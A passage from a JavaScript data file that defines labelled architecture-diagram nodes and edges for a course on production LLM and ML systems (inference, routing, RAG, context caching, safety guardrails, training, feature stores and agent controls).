                    whyItIsHere:
                        "Rolls back committed ERP/Ledger mutations cleanly when downstream APIs permanently fail.",
                    numbers: "Idempotent forward + undo logs"
                },
                {
                    id: "keda",
                    icon: "gpu",
                    title: "KEDA GPU Fleet (NVMe Warm)",
                    sub: "Scale on KV % • 30s Drain",
                    x: 732,
                    y: 112,
                    w: 196,
                    h: 70,
                    whatItDoes:
                        "Autoscales vLLM pods on KV-cache % & queue depth using pre-warmed NVMe tensor streaming and 30s SSE drain.",
                    whyItIsHere:
                        "Replaces 8-minute cold container pulls with ~25s warm scale and zero dropped SSE streams.",
                    numbers: "~25s warm scale | 30% standby"
                },
                {
                    id: "chaos",
                    icon: "telemetry",
                    title: "Zipfian Load & OTel Ops",
                    sub: "p99 Drift + GameDay Drills",
                    x: 732,
                    y: 280,
                    w: 196,
                    h: 68,
                    whatItDoes:
                        "Monitors global p99 TTFT, DLQ depth, and runs Zipfian bimodal prefix replays to validate failover.",
                    whyItIsHere:
                        "Uniform synthetic benchmarks miss KV fragmentation and hot-shard queue pileups.",
                    numbers: "Continuous multi-region telemetry"
                }
            ],
            edges: [
                { from: "geo", to: "bulkhead", step: "1", label: "Residency OK", kind: "sync" },
                { from: "flink", to: "hotvec", step: "2", label: "<800ms Upsert", kind: "async" },
                { from: "flink", to: "dlq", step: "3", label: "3x Fail", kind: "fallback" },
                { from: "bulkhead", to: "saga", step: "4", label: "AIMD + mTLS", kind: "sync" },
                { from: "saga", to: "hotvec", step: "5", label: "Hedged Read", kind: "sync" },
                { from: "saga", to: "keda", step: "6", label: "SSE Stream", kind: "sync" },
                { from: "keda", to: "chaos", step: "7", label: "KV & p99", kind: "async" },
                { from: "keda", to: "geo", step: "8", label: "SSE Downlink", kind: "fallback" }
            ]
        }
    };

    /* ------------------------------------------------------------------------
       10 Core Curriculum Module Diagrams (Part 1 HLD + Part 2 LLD)
    ------------------------------------------------------------------------ */
    window.AI_MODULE_DIAGRAMS = {
        "hld-inference": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Every LLM reply runs in two phases: Prefill reads your entire prompt at once (Compute-bound -> sets TTFT), while Decode generates one token at a time reading weights + KV Cache from GPU HBM memory (Bandwidth-bound -> sets TPOT). Continuous Batching + PagedAttention let 40+ users share one GPU without wasting VRAM.",
            zones: [
                { label: "Scheduler & Batching", x: 12, y: 16, w: 300, h: 324 },
                { label: "Phase 1: Prefill (Compute)", x: 330, y: 16, w: 300, h: 324 },
                { label: "Phase 2: Decode (HBM Bandwidth)", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "sched",
                    icon: "queue",
                    title: "Continuous Batching",
                    sub: "Iteration-Level Swap",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Inserts waiting prompts and removes finished replies at every single token step instead of waiting for whole batches.",
                    whyItIsHere:
                        "Eliminates idle GPU padding wasted on short prompts waiting for long essays.",
                    numbers: "4×–8× higher RPS vs static batching"
                },
                {
                    id: "paged",
                    icon: "cache",
                    title: "PagedAttention Block Table",
                    sub: "16-Token Non-Contiguous Pages",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Maps logical KV-cache token positions to scattered 16-token physical VRAM blocks just like OS Virtual Memory.",
                    whyItIsHere:
                        "Cuts KV VRAM fragmentation from ~60% down to <4% and enables shared prefix blocks.",
                    numbers: "65–85% effective GPU utilization"
                },
                {
                    id: "prefill",
                    icon: "gpu",
                    title: "Chunked Prefill Pass",
                    sub: "Parallel GEMM (512-tok slices)",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Processes prompt tokens in parallel to build initial K/V vectors and emit Token #1 (sets TTFT).",
                    whyItIsHere:
                        "Slicing huge prompts into 512-token chunks stops 32k prompts from freezing active decode streams.",
                    numbers: "Compute-bound (FLOPs) | TTFT < 650ms"
                },
                {
                    id: "kv",
                    icon: "database",
                    title: "GPU HBM KV Cache + GQA",
                    sub: "FP8 Weights + Shared KV Heads",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Stores computed Key/Value vectors across layers so decode never recomputes previous conversation tokens.",
                    whyItIsHere:
                        "GQA shares fewer KV heads across query heads, shrinking KV memory 4×–8× per user.",
                    numbers: "~0.16 MB/token (70B GQA FP8)"
                },
                {
                    id: "decode",
                    icon: "brain",
                    title: "Autoregressive Decode",
                    sub: "1 Token / Step + Speculative",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Streams weights + KV pages from HBM to compute 1 next token per step (or verifies 5 draft tokens in parallel).",
                    whyItIsHere:
                        "Memory-bandwidth bound phase that determines streaming cadence (TPOT).",
                    numbers: "25ms TPOT = 40 tok/s stream"
                },
                {
                    id: "quant",
                    icon: "code",
                    title: "Quantization (FP8 / AWQ)",
                    sub: "2×–4× Smaller Weight Reads",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Compresses 16-bit weights down to 8-bit or 4-bit so fewer bytes cross the HBM memory bus each step.",
                    whyItIsHere:
                        "Turns a 2-GPU 70B deployment into 1 GPU and speeds up decode proportionally.",
                    numbers: "FP8: <0.3% drop, ~1.7× faster"
                }
            ],
            edges: [
                { from: "sched", to: "prefill", step: "1", label: "Slice Prompt", kind: "sync" },
                { from: "prefill", to: "kv", step: "2", label: "Write K/V", kind: "sync" },
                { from: "paged", to: "kv", step: "3", label: "Alloc Pages", kind: "async" },
                { from: "kv", to: "decode", step: "4", label: "Read Past KV", kind: "sync" },
                { from: "quant", to: "decode", step: "5", label: "FP8 Weights", kind: "async" },
                { from: "decode", to: "sched", step: "6", label: "EOS Free Slot", kind: "fallback" }
            ]
        },

        "hld-routing": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Instead of product services calling vendor SDKs directly, one high-speed LLM Gateway sits in the middle: reserving TPM tokens in Redis Lua, routing easy prompts to cheap 8B models, sticking repeated system prompts to warm KV GPUs, and tripping Circuit Breakers across providers during outages.",
            zones: [
                { label: "Apps & Quota Guard", x: 12, y: 16, w: 300, h: 324 },
                { label: "Control Plane Router", x: 330, y: 16, w: 300, h: 324 },
                { label: "Model Pools & Telemetry", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "apps",
                    icon: "client",
                    title: "Product Apps (Virtual Keys)",
                    sub: "OpenAI-Compatible Endpoint",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Sends normalized chat/tool requests with per-team virtual keys and priority tags (P0 interactive vs P2 batch).",
                    whyItIsHere:
                        "Decouples app code from vendor lock-in so models can be swapped centrally.",
                    numbers: "< 18 ms p99 gateway overhead"
                },
                {
                    id: "redis",
                    icon: "cache",
                    title: "Redis Lua TPM / RPM Bucket",
                    sub: "Reserve -> Reconcile Quotas",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Atomically reserves `in + max_out` tokens pre-flight and refunds unused tokens on stream close.",
                    whyItIsHere:
                        "RPM alone fails when one 100k prompt costs 100× more than a 1k prompt.",
                    numbers: "< 2 ms Lua atomic check"
                },
                {
                    id: "clf",
                    icon: "brain",
                    title: "Complexity & Prefix Router",
                    sub: "ModernBERT + Consistent Hash",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Scores query difficulty (<12ms) and hashes leading prompt tokens to warm self-hosted KV-cache GPUs.",
                    whyItIsHere:
                        "75% Small + 25% Frontier blend cuts bills ~72% while prefix hashing lifts cache hits to 65–85%.",
                    numbers: "72% cost reduction"
                },
                {
                    id: "cb",
                    icon: "shield",
                    title: "EWMA Circuit Breaker",
                    sub: "CLOSED -> OPEN -> HALF_OPEN",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Tracks provider error rates/TTFT and fails over across regions/vendors within 15s while shedding P2 batch jobs.",
                    whyItIsHere:
                        "Stops 30s upstream hangs from exhausting gateway connection pools.",
                    numbers: "Trips >5% 5xx/429 in 15–30s"
                },
                {
                    id: "pool",
                    icon: "gpu",
                    title: "Self-Hosted Multi-LoRA / vLLM",
                    sub: "Base 70B + 120MB Adapters",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Serves shared base weights plus hot-swapped tenant LoRA adapters using SGMV kernels.",
                    whyItIsHere:
                        "Eliminates stranded idle GPUs across dozens of fine-tuned models.",
                    numbers: "100 adapters = 12 GB host RAM"
                },
                {
                    id: "cloud",
                    icon: "cloud",
                    title: "Multi-Region Cloud Standby",
                    sub: "Bedrock / Vertex / OpenAI",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Provides burst overflow and regional failover capacity with schema-normalized responses.",
                    whyItIsHere:
                        "Delivers 99.99% availability across independent AI vendors.",
                    numbers: "Keep 30% standby capacity"
                }
            ],
            edges: [
                { from: "apps", to: "redis", step: "1", label: "Reserve TPM", kind: "sync" },
                { from: "apps", to: "clf", step: "2", label: "Route Policy", kind: "sync" },
                { from: "clf", to: "pool", step: "3", label: "Sticky Prefix", kind: "sync" },
                { from: "clf", to: "cb", step: "4", label: "Check Health", kind: "sync" },
                { from: "cb", to: "cloud", step: "5", label: "Failover", kind: "fallback" },
                { from: "pool", to: "redis", step: "6", label: "Refund Unused", kind: "async" }
            ]
        },

        "hld-rag": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Production RAG runs two synchronized halves: an Ingestion pipeline that parses tables into small child chunks linked to larger parent sections (tagged with ACL permissions), and a two-stage Query pipeline that pre-filters ACLs inside Hybrid Vector + BM25 search before a Cross-Encoder Reranker selects the top 6 passages.",
            zones: [
                { label: "Ingestion & Pre-Filter ACL", x: 12, y: 16, w: 300, h: 324 },
                { label: "Stage 1: Hybrid Recall", x: 330, y: 16, w: 300, h: 324 },
                { label: "Stage 2: Precision & Grounding", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "cdc",
                    icon: "document",
                    title: "Layout Parser & Parent-Child",
                    sub: "250-tok Child -> 900-tok Parent",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Extracts clean Markdown tables and links sharp small search chunks to broader parent context blocks.",
                    whyItIsHere:
                        "70% of RAG 'hallucinations' come from broken PDF chunking that severs table headers.",
                    numbers: "< 3–5 min CDC sync SLA"
                },
                {
                    id: "acl",
                    icon: "shield",
                    title: "Pre-Retrieval ACL Filter",
                    sub: "tenant_id + acl_principals[]",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Enforces user/group document permissions *during* index traversal, never post-search.",
                    whyItIsHere:
                        "Post-filtering can drop all 20 hits and return 0 context or leak restricted facts.",
                    numbers: "Single-stage filtered HNSW <35ms"
                },
                {
                    id: "hnsw",
                    icon: "vector",
                    title: "Dense HNSW / SQ8 / DiskANN",
                    sub: "Semantic Meaning Search",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Finds conceptually similar passages ('terminate account' ≈ 'cancel subscription') in ~15ms.",
                    whyItIsHere:
                        "SQ8 cuts HNSW RAM 4× (~24 GB per 10M vectors) while preserving 93–96% recall.",
                    numbers: "Top 50 candidates in 15–30ms"
                },
                {
                    id: "bm25",
                    icon: "code",
                    title: "Sparse BM25 + RRF Merge",
                    sub: "Exact SKUs, Codes & Ranks",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Matches exact error codes/names and merges lists via `Σ 1/(60 + rank)`.",
                    whyItIsHere:
                        "Dense vectors miss exact part IDs; RRF merges both without calibrating score scales.",
                    numbers: "Hybrid Recall@20 ≈ 88–93%"
                },
                {
                    id: "rerank",
                    icon: "brain",
                    title: "Cross-Encoder Reranker",
                    sub: "Top 50 -> Top 6 Parents",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Reads query + each chunk together with full attention to catch negations and dates.",
                    whyItIsHere:
                        "Lifts Precision@5 by +15–25% and cuts downstream LLM input tokens 40–60%.",
                    numbers: "~85ms on 1× L4 GPU"
                },
                {
                    id: "gen",
                    icon: "eval",
                    title: "Grounded LLM + Citations",
                    sub: "Abstain if score < 0.35",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Answers strictly from the 6 parent blocks with clickable `[doc_id]` citations or abstains cleanly.",
                    whyItIsHere:
                        "Prevents confident hallucinations when the knowledge base lacks the answer.",
                    numbers: "Total RAG overhead ~140ms"
                }
            ],
            edges: [
                { from: "cdc", to: "hnsw", step: "1", label: "Upsert Vecs", kind: "async" },
                { from: "acl", to: "hnsw", step: "2", label: "Pre-Filter", kind: "sync" },
                { from: "acl", to: "bm25", step: "3", label: "Pre-Filter", kind: "sync" },
                { from: "hnsw", to: "rerank", step: "4", label: "RRF Top 50", kind: "sync" },
                { from: "bm25", to: "rerank", step: "5", label: "RRF Merge", kind: "sync" },
                { from: "rerank", to: "gen", step: "6", label: "Top 6 Parents", kind: "sync" }
            ]
        },

        "hld-context": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Context Engineering treats the prompt window like an OS memory hierarchy: Semantic Cache answers repeated FAQs in 20ms for $0; static instructions sit at the very top to win 80% KV Prefix Cache discounts; long chats compress via Rolling Summaries + Episodic/Semantic DBs to avoid Context Rot.",
            zones: [
                { label: "Fast Cache Layers", x: 12, y: 16, w: 300, h: 324 },
                { label: "Memory Hierarchy", x: 330, y: 16, w: 300, h: 324 },
                { label: "Prompt Budget Layout", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "semcache",
                    icon: "cache",
                    title: "Semantic Response Cache",
                    sub: "Cosine >= 0.95 + Tenant ACL",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Returns stored answers for semantically identical FAQs in <25ms without calling the LLM.",
                    whyItIsHere:
                        "Cuts 20–45% of repetitive support traffic to $0 LLM spend.",
                    numbers: "Hit < 25ms | Threshold >= 0.95"
                },
                {
                    id: "prefcache",
                    icon: "gpu",
                    title: "KV Prefix Cache (Radix)",
                    sub: "Immutable Top Prefix Blocks",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Reuses GPU KV tensors for static system prompts and tool schemas across consecutive turns.",
                    whyItIsHere:
                        "Saves 50–90% input cost and cuts prefill TTFT 3×–6×.",
                    numbers: "One Date.now() on line 1 busts 100%"
                },
                {
                    id: "rolling",
                    icon: "queue",
                    title: "Rolling Summary Worker",
                    sub: "Compress >6k Turns (10:1)",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Condenses older turns asynchronously into ~600-token structured bullets while keeping last 8 turns verbatim.",
                    whyItIsHere:
                        "Prevents Context Rot and bounds per-turn token growth.",
                    numbers: "10:1 compression ratio"
                },
                {
                    id: "longmem",
                    icon: "database",
                    title: "Episodic & Semantic Memory",
                    sub: "Past Events + Profile Facts",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Retrieves top 3–5 verified user preferences and past session logs (<400 tokens) in <25ms.",
                    whyItIsHere:
                        "Gives cross-week continuity without re-sending 100k raw chat logs.",
                    numbers: "< 25ms fetch | Editable memory UI"
                },
                {
                    id: "packer",
                    icon: "orchestrator",
                    title: "Token Budget Packer",
                    sub: "Static Top -> Volatile Bottom",
                    x: 664,
                    y: 148,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Enforces strict slot caps (15% Sys, 10% Mem, 25% History, 40% RAG at edges, 10% Output) to fight Lost-in-the-Middle.",
                    whyItIsHere:
                        "Keeps TTFT predictable and prevents 40 KB raw tool dumps from drowning instructions.",
                    numbers: "Boosts edge fact recall +15–30%"
                }
            ],
            edges: [
                { from: "semcache", to: "packer", step: "1", label: "Miss -> Build", kind: "sync" },
                { from: "rolling", to: "packer", step: "2", label: "Summary", kind: "sync" },
                { from: "longmem", to: "packer", step: "3", label: "Top 3–5", kind: "sync" },
                { from: "packer", to: "prefcache", step: "4", label: "Static Top", kind: "async" }
            ]
        },

        "hld-safety-evals": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Safety and Evals form a defense-in-depth loop: sub-40ms Input Guardrails + PII Vault run in parallel with RAG; least-privilege tools + HITL contain indirect injections; streaming output checks scan sentences live; and offline CI + 2% online LLM-as-a-Judge catch quality regressions.",
            zones: [
                { label: "Inline Guardrails (<40ms)", x: 12, y: 16, w: 300, h: 324 },
                { label: "Containment & Output Rail", x: 330, y: 16, w: 300, h: 324 },
                { label: "Offline CI & Online Eval Loop", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "inrail",
                    icon: "shield",
                    title: "Parallel Input Guardrail",
                    sub: "DeBERTa Injection + Regex",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Runs concurrently with RAG to catch jailbreaks, Unicode smuggling, and secrets in <35ms.",
                    whyItIsHere:
                        "Parallel execution makes net TTFT overhead approach 0ms.",
                    numbers: "< 35 ms p95 on ONNX / L4"
                },
                {
                    id: "pii",
                    icon: "lock",
                    title: "Reversible PII Token Vault",
                    sub: "<EMAIL_1> in 5m AES Redis",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Masks SSNs/emails/cards before prompts leave the VPC and restores them seamlessly on the outgoing SSE stream.",
                    whyItIsHere:
                        "Satisfies GDPR/HIPAA/SOC2 without degrading answer utility.",
                    numbers: "16–24 char lookahead buffer"
                },
                {
                    id: "trifecta",
                    icon: "orchestrator",
                    title: "Tool & Egress Containment",
                    sub: "Break the Lethal Trifecta",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Blocks external Markdown exfiltration URLs, binds auth server-side, and enforces HITL on write tools.",
                    whyItIsHere:
                        "Prompt wording alone cannot stop indirect injections inside untrusted PDFs/emails.",
                    numbers: "Neutralizes untrusted doc hijacks"
                },
                {
                    id: "outrail",
                    icon: "eval",
                    title: "Sentence Streaming Output Rail",
                    sub: "No Full-Response Buffering",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Checks rolling 1–2 sentence buffers (~25ms) for policy violations or leaked secrets while streaming.",
                    whyItIsHere:
                        "Holding until EOS destroys UX by jumping TTFT from 0.5s to 9s.",
                    numbers: "~25 ms per sentence window"
                },
                {
                    id: "ci",
                    icon: "code",
                    title: "CI Golden + Red-Team Gate",
                    sub: "RAGAS + Adversarial Suite",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Runs 200–1,000 golden + attack cases on every PR and blocks merge if Faithfulness or safety dips.",
                    whyItIsHere:
                        "Prompt changes behave non-monotonically; CI prevents shipping silent regressions.",
                    numbers: "Faithfulness >= 0.92 | Kappa >= 0.80"
                },
                {
                    id: "online",
                    icon: "telemetry",
                    title: "Shadow, Canary & 2% Judge",
                    sub: "Online Faithfulness Drift",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Mirrors read-only shadow traffic (5%) and asynchronously grades 2% live traces + 100% thumbs-down.",
                    whyItIsHere:
                        "Catches production drift for ~$1.6k/mo instead of grading 100% of traffic.",
                    numbers: "1,000 traces -> 95% stat confidence"
                }
            ],
            edges: [
                { from: "inrail", to: "trifecta", step: "1", label: "Clean Input", kind: "sync" },
                { from: "pii", to: "trifecta", step: "2", label: "Tokenized", kind: "sync" },
                { from: "trifecta", to: "outrail", step: "3", label: "Stream Check", kind: "sync" },
                { from: "pii", to: "outrail", step: "4", label: "Detokenize", kind: "async" },
                { from: "outrail", to: "online", step: "5", label: "2% Sample", kind: "async" },
                { from: "online", to: "ci", step: "6", label: "Add Fails", kind: "fallback" }
            ]
        },

        "hld-training": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Building or customizing a model follows a clean pipeline: curate & deduplicate data (MinHash), train across sharded GPUs (FSDP/ZeRO), align behavior via SFT + DPO/GRPO preference tuning, and optionally distill a slow 400B Frontier Teacher down into a fast, cheap 8B Student model.",
            zones: [
                { label: "Data Curation & Pre-Training", x: 12, y: 16, w: 300, h: 324 },
                { label: "Post-Training Alignment", x: 330, y: 16, w: 300, h: 324 },
                { label: "Distillation & Serving Gate", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "etl",
                    icon: "document",
                    title: "Data ETL & MinHash Dedup",
                    sub: "Quality • PII Scrub • Parquet",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Filters noisy web/internal text, removes near-duplicates via MinHash/LSH, strips PII, and packs BPE tokens.",
                    whyItIsHere:
                        "Prevents memorization leaks and benchmark contamination.",
                    numbers: "Shrinks raw web crawls 70–85%"
                },
                {
                    id: "fsdp",
                    icon: "gpu",
                    title: "Distributed FSDP / 3D Train",
                    sub: "Shard Weights + Adam States",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Shards BF16 weights, gradients, and FP32 Adam states (~16 B/param) across multi-GPU InfiniBand clusters.",
                    whyItIsHere:
                        "70B AdamW training needs ~1.12 TB VRAM—14× larger than one H100.",
                    numbers: "42–55% MFU | Async S3 checkpoints"
                },
                {
                    id: "sft",
                    icon: "code",
                    title: "SFT (Instruction Tuning)",
                    sub: "10k–100k Curated Pairs",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Teaches a base next-token predictor how to follow instructions, use JSON tools, and format citations.",
                    whyItIsHere:
                        "Quality beats quantity: 50k clean traces outperform 5M noisy scrapes.",
                    numbers: "QLoRA trains 70B on 1× 80GB GPU"
                },
                {
                    id: "dpo",
                    icon: "eval",
                    title: "Preference Align (DPO / GRPO)",
                    sub: "Chosen > Rejected / Unit Tests",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Optimizes preferred helpful/concise/safe replies directly (DPO) or against verifiable code/math tests (GRPO).",
                    whyItIsHere:
                        "DPO cuts alignment GPU memory ~50% compared to 4-model PPO RLHF.",
                    numbers: "50% less VRAM than PPO RLHF"
                },
                {
                    id: "distill",
                    icon: "brain",
                    title: "Knowledge Distillation",
                    sub: "400B Teacher -> 8B Student",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Uses a Frontier Teacher offline to generate verified domain traces, then fine-tunes a fast 8B Student.",
                    whyItIsHere:
                        "Delivers 92–97% Frontier accuracy at 10×–25× lower serving cost and <200ms TTFT.",
                    numbers: "10×–25× cheaper in production"
                },
                {
                    id: "gate",
                    icon: "shield",
                    title: "Holdout + Safety Eval Gate",
                    sub: "Blocks Catastrophic Forgetting",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Tests general reasoning retention + Red-Team safety refusal before publishing weights to vLLM.",
                    whyItIsHere:
                        "Even benign fine-tuning can erode built-in safety guardrails.",
                    numbers: "Mix 5–10% safety replay data"
                }
            ],
            edges: [
                { from: "etl", to: "fsdp", step: "1", label: "Packed Shards", kind: "async" },
                { from: "fsdp", to: "sft", step: "2", label: "Base Weights", kind: "sync" },
                { from: "sft", to: "dpo", step: "3", label: "Instruct Model", kind: "sync" },
                { from: "dpo", to: "distill", step: "4", label: "Teacher Traces", kind: "async" },
                { from: "dpo", to: "gate", step: "5", label: "Eval Aligned", kind: "sync" },
                { from: "distill", to: "gate", step: "6", label: "Eval Student", kind: "sync" }
            ]
        },

        "hld-classic-ml": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Predictive ML systems (fraud, ranking, ETA) target 5–35ms end-to-end—not multi-second streaming. The #1 architectural centerpiece is a unified Feature Store that feeds identical transforms to BOTH offline Point-in-Time training tables (preventing future data leakage) and a <10ms Redis Online Store.",
            zones: [
                { label: "Unified Feature Plane", x: 12, y: 16, w: 300, h: 324 },
                { label: "Offline Training & CI", x: 330, y: 16, w: 300, h: 324 },
                { label: "Sub-20ms Live Scoring & Drift", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "stream",
                    icon: "queue",
                    title: "Kafka + Flink Stream Feats",
                    sub: "5m Sliding Counts (<2s)",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Computes real-time rolling features (failed logins in 5m, card velocity) once from a single feature definition.",
                    whyItIsHere:
                        "Single-definition pipelines prevent Training-Serving Skew.",
                    numbers: "< 2s streaming feature freshness"
                },
                {
                    id: "fstore",
                    icon: "cache",
                    title: "Online + Offline Feature Store",
                    sub: "Redis (<8ms) + Parquet/Iceberg",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Syncs identical features to low-latency Redis for online inference and Iceberg/Parquet for offline training.",
                    whyItIsHere:
                        "Guarantees live checkout scoring gets features in <8–15ms.",
                    numbers: "20k+ QPS | Fallback if >12ms"
                },
                {
                    id: "pit",
                    icon: "database",
                    title: "Point-in-Time Training Join",
                    sub: "As-Of Timestamp (No Leakage)",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Joins each historical label strictly with feature values recorded *before* the prediction timestamp.",
                    whyItIsHere:
                        "Stops future chargeback data from leaking into training rows (fake 0.99 AUC).",
                    numbers: "Zero temporal target leakage"
                },
                {
                    id: "train",
                    icon: "brain",
                    title: "LightGBM / DCNv2 + Registry",
                    sub: "AUC-PR • Calibration • Shadow",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Trains fast tabular/deep models, exports optimized ONNX artifacts, and validates shadow parity.",
                    whyItIsHere:
                        "ONNX LightGBM scores 100 candidates in 1–4ms on CPU.",
                    numbers: "1–4 ms ONNX CPU scoring"
                },
                {
                    id: "score",
                    icon: "gpu",
                    title: "Real-Time Scoring Service",
                    sub: "ONNX / Triton (<18ms p99)",
                    x: 664,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Hydrates 45 live Redis features, runs ONNX inference, applies business rules, and emits Outbox audit logs.",
                    whyItIsHere:
                        "Hits 35ms checkout SLAs with graceful fallback heuristics if Redis blips.",
                    numbers: "18 ms total p99 @ 20k QPS"
                },
                {
                    id: "drift",
                    icon: "alert",
                    title: "Data Drift & Delayed Label Ops",
                    sub: "Hourly PSI + 30d Concept Check",
                    x: 664,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Watches hourly feature PSI/null spikes immediately and tracks delayed fraud labels over 30–60 days.",
                    whyItIsHere:
                        "Catches broken upstream app fields long before delayed chargeback labels arrive.",
                    numbers: "Alert if PSI > 0.20 or null > 2%"
                }
            ],
            edges: [
                { from: "stream", to: "fstore", step: "1", label: "Dual Sink", kind: "async" },
                { from: "fstore", to: "pit", step: "2", label: "As-Of Join", kind: "async" },
                { from: "pit", to: "train", step: "3", label: "Clean Dataset", kind: "sync" },
                { from: "train", to: "score", step: "4", label: "Deploy ONNX", kind: "async" },
                { from: "fstore", to: "score", step: "5", label: "<8ms Lookup", kind: "sync" },
                { from: "score", to: "drift", step: "6", label: "Log Feats", kind: "async" },
                { from: "drift", to: "train", step: "7", label: "CT Retrain", kind: "fallback" }
            ]
        },

        "lld-agents": {
            viewBox: "0 0 960 360",
            gradWalkthrough:
                "Production agents wrap unpredictable LLM loops inside four deterministic guardrails: dynamic MCP Tool RAG (keeping <15 tools in context), strict JSON Schema + server-bound auth validation, Idempotency Keys + Loop Circuit Breakers, and durable Postgres HITL Checkpoints for high-risk mutations.",
            zones: [
                { label: "Reasoning & Tool Discovery", x: 12, y: 16, w: 300, h: 324 },
                { label: "Policy, Loop & HITL Guards", x: 330, y: 16, w: 300, h: 324 },
                { label: "Sandboxed / Idempotent Exec", x: 648, y: 16, w: 300, h: 324 }
            ],
            nodes: [
                {
                    id: "loop",
                    icon: "orchestrator",
                    title: "ReAct / Planner StateGraph",
                    sub: "max_steps=8 • max_usd=$0.20",
                    x: 28,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Drives step-by-step reasoning or parallel DAG subtasks while enforcing hard token, step, and wall-clock caps.",
                    whyItIsHere:
                        "Caps worst-case runaway cost blast radius regardless of model behavior.",
                    numbers: "max_steps=8 | max_wall=30s"
                },
                {
                    id: "mcp",
                    icon: "globe",
                    title: "MCP Servers + Tool RAG",
                    sub: "100+ Tools -> Top 8 Schemas",
                    x: 28,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Standardizes external integrations via MCP JSON-RPC servers and retrieves only the top 6–10 relevant schemas per turn.",
                    whyItIsHere:
                        "Tool accuracy plunges above 20 tools; Tool RAG cuts schema tokens 15×.",
                    numbers: "~1,200 tok vs ~18,000 tok"
                },
                {
                    id: "val",
                    icon: "shield",
                    title: "Zod Validation & Server Auth",
                    sub: "Bind JWT user_id + Loop Check",
                    x: 346,
                    y: 72,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Validates JSON args, injects `tenant_id` strictly from JWT, and trips if the same failing tool repeats twice.",
                    whyItIsHere:
                        "Prevents IDOR privilege escalation and infinite retry doom loops.",
                    numbers: "duplicateCallThreshold = 2"
                },
                {
                    id: "hitl",
                    icon: "eval",
                    title: "Durable HITL Checkpoint",
                    sub: "Postgres AWAITING_APPROVAL",
                    x: 346,
                    y: 224,
                    w: 268,
                    h: 68,
                    whatItDoes:
                        "Pauses high-risk writes (`issue_refund`, `deploy`), frees worker RAM, and verifies OCC version on human resume.",
